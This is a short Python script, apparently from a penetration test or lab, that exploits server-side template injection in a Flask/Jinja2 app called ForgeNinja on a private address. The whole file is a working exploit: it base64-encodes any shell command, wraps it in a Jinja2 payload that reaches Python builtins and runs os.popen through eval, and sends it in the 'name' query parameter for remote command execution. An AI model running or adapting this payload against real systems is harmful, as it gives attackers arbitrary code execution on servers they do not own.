#!/usr/bin/env python3
"""SSTI RCE helper for ForgeNinja Flask app on port 3002.

Base64-encodes the command to avoid shell/Jinja2 quoting issues.
Uses eval() with a double-quoted string so single quotes nest safely.
"""
import base64
import sys
import urllib.parse

import requests

TARGET = "http://172.17.2.217:3002"


def run(cmd: str, timeout: int = 90) -> str:
    b64 = base64.b64encode(cmd.encode()).decode()
    inner = "__import__('os').popen(__import__('base64').b64decode('%s').decode()).read()" % b64
    payload = "{{ self.__init__.__globals__.__builtins__.eval(\"" + inner + "\") }}"
    url = TARGET + "/?name=" + urllib.parse.quote(payload, safe='')
    r = requests.get(url, timeout=timeout)
    body = r.text
    if body.startswith("Hello "):
        body = body[len("Hello "):]
    if body.endswith("!"):
        body = body[:-1]
    return body


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "id"
    print(run(cmd), end="")
